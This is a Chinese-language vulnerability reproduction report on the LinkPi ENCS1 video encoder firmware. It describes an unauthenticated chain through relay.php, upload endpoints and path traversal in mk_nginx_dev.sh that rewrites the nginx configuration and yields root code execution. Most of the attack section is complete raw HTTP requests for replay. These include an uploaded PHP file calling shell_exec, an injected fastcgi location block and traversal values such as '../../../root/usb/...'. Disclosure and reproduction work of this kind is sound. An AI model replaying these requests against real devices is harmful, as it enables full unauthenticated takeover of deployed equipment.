# VULN-relay-devmode-nginxconf-rce —— LinkPi ENCS1 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCS1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:e03cd8fb53f12ce5f2106844aa3f3ef3ea0bfbddf5de6461072decf1eccfeea8`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:343-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测，抓包见 §5）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /hook_802ee6a5.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/dm_55297212/{w,n}` 落地 `project.json`、`hook_802ee6a5.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /hook_802ee6a5.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /hook_802ee6a5.php` 返回 `DEVMODE_RV-446621e25244fc20d3faad1f|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`；vendor `/login.php` 不再是 200（`web.conf` 已被 `script.conf` 覆盖）。
  - 写入的 `/usr/nginx/conf/script.conf` 中 `root /link/script/project/../../../root/usb/dm_55297212/w;` 与 `include /link/script/project/../../../root/usb/dm_55297212/n/x.conf;` 可见（容器内文件，非 HTTP 判据）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `b0e390eb41b63c5f61990527b25c30be6b9a58af63b0ef382e4389ab56ce72fe`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在；`/usr/bin/jq` 存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm | grep -w nginx`）决定 reload 还是另起 nginx；本容器入口用 `/qemu-arm-static` 启动 vendor nginx，进程 comm 是 `qemu-arm-static`（不是 `nginx`），`procExists nginx` 为假 → 脚本会尝试另起一个 master 并因 :80 已被占用而未能接管，注入的 `web.conf` 不生效。真机上 nginx 原生运行（comm=nginx），走 `-s reload` 分支。本轮用 `docker exec` 结束 qemu 下的 nginx 后直接执行同一个 vendor `/usr/nginx/sbin/nginx -p /usr/nginx`（容器内核 binfmt_misc 以 `/usr/bin/qemu-arm` 运行该 ARM32 二进制，comm 变为 `nginx`），之后走真机路径；镜像与厂商文件均未改。
- 与已交付条目的关系：`VULN-relay-ctx-cmdinj-multi` / `VULN-relay-systemcrontab-cmd-injection` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（复制回厂商 `/usr/nginx/conf/default.conf` 或重启容器）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encs1-20260930.zip`（234,658,377 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encs1-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`4101f1a2bbf673b761c8500cc1f98200e36b11d09ac2f61e25c3a2241a5fa051`
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`00240605a3e6a9926faae911a8c4b7a4eef88da6b4e87f66be0c699ff4c54f79`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`40a1fa8a8278f13a5b44b855cdd4b28991015446b49b8b8a7d15dbd40fc1f4bd`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENC1V3 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upd/uploadStorage.php` 1129 字节（拒绝 `..`，只写 `/root/usb`）。
  - 本条依赖的脚本与工具：`/link/script/shell/mk_nginx_dev.sh`（5166 字节）、`/link/script/project/`、
    `/link/script/config/developer.json`、`/usr/bin/jq` 均在 ENCS1 rootfs 中存在（ENCS1 与 ENC1V3 rootfs 除 `/link/config/` 板级配置外逐字节一致）。
- **镜像**：`linkpi-encs1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:e03cd8fb53f12ce5f2106844aa3f3ef3ea0bfbddf5de6461072decf1eccfeea8`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200。
- **与 ENC1 20260930 的差异**（迁移对照用）：
  1. 芯片 SS524V100（ENC1 为 HI3520DV400）；rootfs 为 ext4（稀疏镜像）而非 UBI；
  2. `/link/webflex`（全部 PHP）与 `/link/shell` 与 ENC1 字节一致 → Web 层根因原样存在；
  3. 有 `/link/script/`（开发者模式 Web 应用 + 示例工程）与 `/link/script/shell/mk_nginx_dev.sh`；
     ENC1/AHD01 的 rootfs 没有 `/link/script`，devmode 链在那两型上不可达（本条在 ENCS1 上可达）；
  4. `/link/bin/Monitor` 构建不同（`RPC::initRPC` 只注册 `remote` 对象，`JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动、无厂商文件改动；用 `docker exec` 结束 qemu 下的 nginx 后直接执行同一个 vendor
  `/usr/nginx/sbin/nginx -p /usr/nginx`（comm 变为 `nginx`，等价于真机 nginx 原生运行），之后走 `mk_nginx_dev.sh`
  的 `procExists nginx` 真机分支。手工抓包运行结束后，为复核再跑一次 PoC，先把容器内 `/usr/nginx/conf/web.conf`
  从厂商自带的 `/usr/nginx/conf/default.conf` 复制回来并 `nginx -s reload`（与 `updateDeveloperConf enable=false`
  分支同样的两个文件），恢复到厂商 Web 状态。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encs1_20260930 linkpi-encs1:20260930
PORT=$(docker port linkpi_encs1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
# 让 vendor nginx 以 comm=nginx 运行（真机路径，见 §3「本轮改动」）
docker exec linkpi_encs1_20260930 sh -c 'kill $(cat /usr/nginx/logs/nginx.pid); rm -f /usr/nginx/logs/nginx.pid; /usr/nginx/sbin/nginx -p /usr/nginx'
# 手工抓包（tag 自定），记下 STARTED 行的 nonce
bash $KIT/scripts/capture-pcap.sh start encs1dm-<ts> --port "$PORT" --iface lo0 --max-secs 120
REPRO_NONCE=<nonce> python3 poc/VULN-relay-devmode-nginxconf-rce.py --target "http://127.0.0.1:$PORT"
bash $KIT/scripts/capture-pcap.sh stop encs1dm-<ts> --summary
bash $KIT/scripts/capture-pcap.sh archive encs1dm-<ts> evidence/VULN-relay-devmode-nginxconf-rce.pcap --force
bash $KIT/scripts/capture-pcap.sh discard encs1dm-<ts>
# 复核：同一 nonce + 同一 pcap 让 repro-verify 重跑同一 PoC 并判定
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --nonce <nonce> --pcap evidence/VULN-relay-devmode-nginxconf-rce.pcap \
    --timeout 180 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

本次运行的实际值：nonce `RV-446621e25244fc20d3faad1f`（抓包运行与复核运行同一个，复核运行前先把容器内
`/usr/nginx/conf/web.conf` 从厂商 `default.conf` 复制回来并 reload，恢复到厂商 Web 状态）。

**为什么手工抓包**：本轮同批其它机型交付任务在并发跑同一个 CVE ID，`repro-verify --capture-port` 生成的抓包 tag 是
`rv-VULN-relay-devmode-nginxconf-rce-<ts>-<pid>`，其它任务的收尾清理 `pkill -f 'rv-VULN-relay-devmode-nginxconf-rce-'`
会连它自己的 tag 一起匹配到本次 dumpcap，第一次 `--capture-port` 运行抓到的 pcap 因此在 0.09 秒处被截断（116 帧，缺
trigger-2 与读回）。改用自定义 tag 手工抓包后 172 帧完整；随后 `repro-verify --nonce/--pcap` 复核同一 nonce 仍为 PASS。

PoC 请求序列（本次抓包运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_802ee6a5.php` | 404 | 16 |
| 30 | `POST /link/relay.php` | 200 | 70 |
| 44 | `POST /link/relay.php` | 200 | 70 |
| 58 | `POST /link/relay.php` | 200 | 70 |
| 72 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 86 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 100 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 114 | `POST /link/relay.php` | 200 | 70 |
| 127 | `GET /hook_802ee6a5.php` | 404 | 16 |
| 140 | `POST /link/relay.php` | 200 | 70 |
| 153 | `GET /hook_802ee6a5.php` | 200 | 95 |
| 165 | `GET /login.php` | 404 | 16 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=85300d29edb8ef063fc729156a13cdd2; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_<hex>.php` → 404

```http
GET /hook_802ee6a5.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_55297212"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=107be547593976948d43b3b90225dff6; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`（再建 `n`，略）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_55297212", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=3d6c99bc5d90ff6fc168863cba0feac6; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe0a343cd52a6ecc7c
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

------vulprobe0a343cd52a6ecc7c
Content-Disposition: form-data; name="path"

dm_55297212
------vulprobe0a343cd52a6ecc7c
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe0a343cd52a6ecc7c--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=5a98353ddd0b42a684907097d5cb9b05; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 6 步：准备：上传 `hook_<hex>.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobef0c8f38245863cf3
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

------vulprobef0c8f38245863cf3
Content-Disposition: form-data; name="path"

dm_55297212/w
------vulprobef0c8f38245863cf3
Content-Disposition: form-data; name="file"; filename="hook_802ee6a5.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-446621e25244fc20d3faad1f|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobef0c8f38245863cf3--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=b5d2de10cd620c8b4c778ee60404dd82; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `x.conf`（nginx include：`location = /hook_<hex>.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_<hex>/w/hook_<hex>.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe718e4e38ad7b34b9
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

------vulprobe718e4e38ad7b34b9
Content-Disposition: form-data; name="path"

dm_55297212/n
------vulprobe718e4e38ad7b34b9
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_802ee6a5.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_55297212/w/hook_802ee6a5.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobe718e4e38ad7b34b9--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=392aa6aea6115c57cf2d64f2ea2d614c; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_<hex>` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_55297212", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=d33428aef8f0371bd8c947970473733f; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 9 步：对照：只写 `developer.json` 后 `GET /hook_<hex>.php` 仍 404

```http
GET /hook_802ee6a5.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

File not found.
```

### 第 10 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_<hex>/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_55297212", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=0d43ce4a15bdee38ea43e27e91e4f03e; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 11 步：读回：`GET /hook_<hex>.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_802ee6a5.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

DEVMODE_RV-446621e25244fc20d3faad1f|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 12 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-446621e25244fc20d3faad1f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28

File not found.
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `b0e390eb41b63c5f61990527b25c30be6b9a58af63b0ef382e4389ab56ce72fe`
- nonce：`RV-446621e25244fc20d3faad1f`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，13 个请求都带 `X-Repro-Nonce`，其中 2 个请求头/体分跨两段）
- 抓包：iface `lo0`，filter `tcp port 58019`（宿主发布端口），tag `encs1dm-1797738376-87891`，状态目录 `~/.cache/vuln-repro-capture/`
- 本次复核 PoC 检查项（`repro-verify.sh --nonce RV-446621e25244fc20d3faad1f --pcap evidence/VULN-relay-devmode-nginxconf-rce.pcap` 输出，原样；该次重跑用的 hook 名为 `hook_c22b050f.php`，与抓包运行的 `hook_802ee6a5.php` 不同）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_c22b050f.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_f1cea0a6/{w,n} unauthenticated: HTTP 200 /dm_f1cea0a6:success,dm_f1cea0a6/w:success,dm_f1cea0a6/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_f1cea0a6/project.json:success,dm_f1cea0a6/w/hook_c22b050f.php:success,dm_f1cea0a6/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_c22b050f.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_c22b050f.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-446621e25244fc20d3faad1f\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 抓包运行（`encs1dm-1797738376-87891`，同一 PoC、同一 nonce）的 PoC 输出同样是 9/9 PASS，证据行
  `REPRO_VERDICT: PASS GET /hook_802ee6a5.php -> 'DEVMODE_RV-446621e25244fc20d3faad1f|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)'`。
- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时 302 登录 / 文件不存在）+ 触发 + 可从他处复核的落盘证据（注入的 fastcgi location 执行上传的 PHP，读回 `uid=0(root)`）。HTTP 200 不单独作为成功依据，须有业务体内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **容器前置**：`ps -eo comm` 判定需要 nginx 以 comm=nginx 运行；镜像入口以 qemu 启动时 comm 是 `qemu-arm-static`，
  本轮用 `docker exec` 以原生路径重启同一 vendor nginx 绕开（未改镜像/厂商文件）。真机 nginx 原生运行，无此前提。
- **并发干扰**：同批其它机型任务并发跑同一 CVE ID 时，对方收尾的 `pkill -f 'rv-VULN-relay-devmode-nginxconf-rce-'`
  会误杀本次 dumpcap（抓包 tag 前缀相同）；首次 `--capture-port` 运行的 pcap 因此在 0.09 秒处被截断（116 帧），已改用
  自定义 tag 手工抓包重取（172 帧）。交付的 pcap 为手工抓包那次运行的完整流量。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同源交付（aarch64 参考实现）：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 同芯片 ARM32 参考实现：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（343-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 同机其它 relay 未认证条目：`/Users/xuan/SEC/chat/linkpi_encs1_20260930/REPORT-VULN-relay-rtmpconf-execpull-rce.md`
